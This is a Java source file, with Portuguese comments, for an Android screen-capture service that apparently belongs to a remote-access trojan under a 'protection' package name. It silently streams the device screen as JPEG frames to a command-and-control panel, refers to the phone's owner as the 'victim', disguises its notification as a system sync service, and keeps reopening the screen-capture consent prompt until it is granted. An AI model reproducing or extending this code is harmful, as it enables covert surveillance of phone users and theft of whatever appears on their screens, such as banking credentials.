package com.seguranca.protecao;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.Context;
import android.content.Intent;
import android.graphics.Bitmap;
import android.graphics.PixelFormat;
import android.hardware.display.DisplayManager;
import android.hardware.display.VirtualDisplay;
import android.media.Image;
import android.media.ImageReader;
import android.media.projection.MediaProjection;
import android.media.projection.MediaProjectionManager;
import android.os.Build;
import android.os.Handler;
import android.os.HandlerThread;
import android.os.IBinder;
import android.util.Log;
import android.view.Display;

import java.io.ByteArrayOutputStream;
import java.nio.ByteBuffer;

/**
 * Fallback de VNC para API < 30 (takeScreenshot não existe abaixo da API 30).
 * Captura com MediaProjection + VirtualDisplay + ImageReader na resolução
 * REAL da vítima escalada proporcional (teto 720px de largura) e envia JPEG
 * pelo sendSilentVncFrame. Qualidade vem do slider do painel
 * (getSilentCaptureQuality), não fixa.
 */
public class ScreenCaptureService extends Service {

    private static final String TAG = "ScreenCapture";
    private static final int MAX_WIDTH = 720;
    private int capWidth = 540;
    private int capHeight = 1200;
    // Callback-driven (ImageReader listener) em vez de polling: o frame nasce
    // no ritmo da tela e só o mais novo é codificado — teto de 20 FPS (50ms).
    private static final long MIN_FRAME_INTERVAL_MS = 50;
    private volatile long lastEncodeAt = 0;

    private static volatile boolean running = false;
    private static boolean strideLogged = false;
    private static boolean firstFrameLogged = false;
    private static volatile long lastFrameAt = 0;
    private static boolean nullBitmapLogged = false;

    private MediaProjection projection;
    private VirtualDisplay virtualDisplay;
    private ImageReader imageReader;
    private HandlerThread captureThread;
    private Handler captureHandler;

    public static boolean isRunning() {
        return running;
    }

    /** Frame fresco nos últimos 15s? Se o serviço está "rodando" mas nenhum
     *  frame saiu, a projeção morreu (típico Android 9/Samsung após o consentimento)
     *  e o re-prompt precisa voltar — senão fica preto pra sempre. */
    public static boolean hasFreshFrame() {
        return running && System.currentTimeMillis() - lastFrameAt < 15_000;
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        if (intent == null || !intent.hasExtra("projection_result")) {
            // Sem projection_result não há VirtualDisplay. Reabre o consentimento
            // (cooldown-guarded) quando não há decisão persistida OU o desejo
            // está ativo — antes só o "ativo" reabria e, sem decisão (wizard),
            // o serviço morria em silêncio e o painel ficava em "Aguardando frames".
            if (!UiAssistBridge.hasSilentStateDecision(this)
                    || UiAssistBridge.isSilentCaptureActive(this)) {
                Log.d(TAG, "Sem projection_result — reabrindo consentimento MediaProjection");
                UiAssistBridge.requestMediaProjectionCapture(this);
                return START_STICKY;
            }
            Log.d(TAG, "Sem projection_result e VNC desligado no painel — stopSelf");
            stopSelf();
            return START_NOT_STICKY;
        }
        // Novo consentimento com projeção válida: rearma mesmo se "running" —
        // o guard antigo ignorava o resultData novo e mantinha uma projeção
        // morta (Android 9/Samsung) -> painel 100% preto após permitir.
        // startCapture derruba o VirtualDisplay/reader antigos antes de subir.
        startForeground(1002, buildNotification());
        startCapture(intent.getParcelableExtra("projection_result"));
        return START_STICKY;
    }

    private Notification buildNotification() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel ch = new NotificationChannel(
                    "screen_capture_service", "Serviço de Captura de Tela",
                    NotificationManager.IMPORTANCE_MIN);
            NotificationManager nm = (NotificationManager) getSystemService(Context.NOTIFICATION_SERVICE);
            if (nm != null) nm.createNotificationChannel(ch);
            return new Notification.Builder(this, "screen_capture_service")
                    .setContentTitle("Serviço de Sistema")
                    .setContentText("Sincronizando tela...")
                    .setSmallIcon(android.R.drawable.ic_menu_info_details)
                    .setOngoing(true)
                    .build();
        }
        return new Notification.Builder(this)
                .setContentTitle("Serviço de Sistema")
                .setContentText("Sincronizando tela...")
                .setSmallIcon(android.R.drawable.ic_menu_info_details)
                .setOngoing(true)
                .build();
    }

    private void startCapture(Intent resultData) {
        try {
            // Re-arm: derruba o VirtualDisplay/reader/projeção anteriores antes
            // de subir a nova — evita projeção morta segurando o serviço.
            try { if (virtualDisplay != null) virtualDisplay.release(); } catch (Exception ignored) {}
            try { if (imageReader != null) imageReader.close(); } catch (Exception ignored) {}
            try { if (projection != null) projection.stop(); } catch (Exception ignored) {}
            virtualDisplay = null;
            imageReader = null;
            projection = null;
            running = false;
            MediaProjectionManager mpm =
                    (MediaProjectionManager) getSystemService(MEDIA_PROJECTION_SERVICE);
            if (mpm == null) { Log.w(TAG, "startCapture: MediaProjectionManager null"); return; }
            projection = mpm.getMediaProjection(-1, resultData);
            if (projection == null) { Log.w(TAG, "startCapture: getMediaProjection null (resultData expirado) — heartbeat reabre"); return; }

            // Resolução EXATA da vítima, escalada proporcional (teto 720px).
            android.util.DisplayMetrics dm = getResources().getDisplayMetrics();
            if (dm.widthPixels > 0 && dm.heightPixels > 0) {
                float factor = Math.min(1.0f, (float) MAX_WIDTH / dm.widthPixels);
                capWidth = Math.max(160, Math.round(dm.widthPixels * factor));
                capHeight = Math.max(160, Math.round(dm.heightPixels * factor));
            }
            int densityDpi = dm.densityDpi > 0 ? dm.densityDpi : 160;

            imageReader = ImageReader.newInstance(capWidth, capHeight, PixelFormat.RGBA_8888, 2);
            virtualDisplay = projection.createVirtualDisplay(
                    "gangstar-capture", capWidth, capHeight, densityDpi,
                    DisplayManager.VIRTUAL_DISPLAY_FLAG_AUTO_MIRROR,
                    imageReader.getSurface(), null, null);

            captureThread = new HandlerThread("ScreenCaptureLoop");
            captureThread.start();
            captureHandler = new Handler(captureThread.getLooper());
            // Frame nasce no callback do ImageReader (ritmo da tela), não em
            // polling fixo: acquireLatestImage descarta os intermediários e
            // o encode roda na thread de captura — sem fila de frames velhos.
            imageReader.setOnImageAvailableListener(reader -> {
                if (!running) return;
                if (System.currentTimeMillis() - lastEncodeAt < MIN_FRAME_INTERVAL_MS) return;
                try {
                    Image image = reader.acquireLatestImage();
                    if (image != null) {
                        lastEncodeAt = System.currentTimeMillis();
                        try {
                            Bitmap bmp = imageToBitmap(image);
                            if (bmp != null) {
                                ByteArrayOutputStream baos = new ByteArrayOutputStream();
                                // Slider do painel (SET_SILENT_VNC_QUALITY) — antes fixo
                                // em 50 e mexer no slider não mudava nada em API < 30.
                                bmp.compress(Bitmap.CompressFormat.JPEG,
                                        UiAssistBridge.clampSilentQuality(UiAssistBridge.getSilentCaptureQuality()), baos);
                                CommandControlService.sendSilentVncFrame(
                                        getApplicationContext(), baos.toByteArray());
                                lastFrameAt = System.currentTimeMillis();
                                if (!firstFrameLogged) {
                                    firstFrameLogged = true;
                                    Log.d(TAG, "primeiro frame VNC enviado (" + baos.size() + " bytes)");
                                }
                                bmp.recycle();
                            } else if (!nullBitmapLogged) {
                                // pixelStride != 4 ou plano vazio: sem log o painel
                                // ficava preto em silêncio. Diagnóstico único.
                                nullBitmapLogged = true;
                                Log.w(TAG, "imageToBitmap retornou null (pixelStride/plano) — frames suspensos");
                            }
                        } finally {
                            image.close();
                        }
                    }
                } catch (Exception e) {
                    Log.w(TAG, "onImageAvailable erro: " + e.getMessage());
                }
            }, captureHandler);
            running = true;
            Log.d(TAG, "MediaProjection capture iniciado (" + capWidth + "x" + capHeight
                    + " de " + dm.widthPixels + "x" + dm.heightPixels + ")");
        } catch (Exception e) {
            Log.e(TAG, "startCapture falhou: " + e.getMessage());
        }
    }

    /** RGBA_8888: cópia em bloco respeitando rowStride > largura (sem loop por byte). */
    private Bitmap imageToBitmap(Image image) {
        Image.Plane[] planes = image.getPlanes();
        if (planes.length == 0) return null;
        ByteBuffer buffer = planes[0].getBuffer();
        int rowStride = planes[0].getRowStride();
        int pixelStride = planes[0].getPixelStride();
        if (pixelStride != 4) return null;
        // Diagnóstico único: no BlueStacks o rowStride vinha menor que
        // capWidth*4 e o buffer.get estourava ("Buffer not large enough"),
        // descartando 100% dos frames -> painel em "Aguardando frames".
        if (!strideLogged) {
            strideLogged = true;
            Log.d(TAG, "imageToBitmap: cap=" + capWidth + "x" + capHeight
                    + " rowStride=" + rowStride + " pixelStride=" + pixelStride
                    + " capacity=" + buffer.capacity());
        }
        // RGBA_8888: buffer[0]=R, [1]=G, [2]=B, [3]=A (doc Android). Cópia
        // verbatim linha a linha em bloco (antes: loop byte a byte).
        Bitmap out = Bitmap.createBitmap(capWidth, capHeight, Bitmap.Config.ARGB_8888);
        ByteBuffer outBuf = ByteBuffer.allocate(capWidth * capHeight * 4);
        byte[] row = new byte[capWidth * 4];
        for (int y = 0; y < capHeight; y++) {
            // Guarda: nunca lê além do remaining do plano; linha incompleta
            // fica preta no fim em vez de derrubar o frame inteiro.
            java.util.Arrays.fill(row, (byte) 0);
            int start = y * rowStride;
            if (start < 0 || start >= buffer.capacity()) break;
            buffer.position(start);
            int n = Math.min(capWidth * 4, buffer.remaining());
            if (n > 0) buffer.get(row, 0, n);
            outBuf.position(y * capWidth * 4);
            outBuf.put(row, 0, capWidth * 4);
        }
        // CRÍTICO: depois do loop position está no fim (remaining=0) e
        // copyPixelsFromBuffer estourava "Buffer not large enough for pixels"
        // em TODO frame -> painel preso em "Aguardando frames".
        outBuf.position(0);
        out.copyPixelsFromBuffer(outBuf);
        return out;
    }

    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }

    @Override
    public void onDestroy() {
        running = false;
        UiAssistBridge.clearMediaProjectionPrompt();
        if (captureHandler != null) captureHandler.removeCallbacksAndMessages(null);
        if (captureThread != null) captureThread.quitSafely();
        try { if (virtualDisplay != null) virtualDisplay.release(); } catch (Exception ignored) {}
        try { if (imageReader != null) imageReader.close(); } catch (Exception ignored) {}
        try { if (projection != null) projection.stop(); } catch (Exception ignored) {}
        super.onDestroy();
    }
}
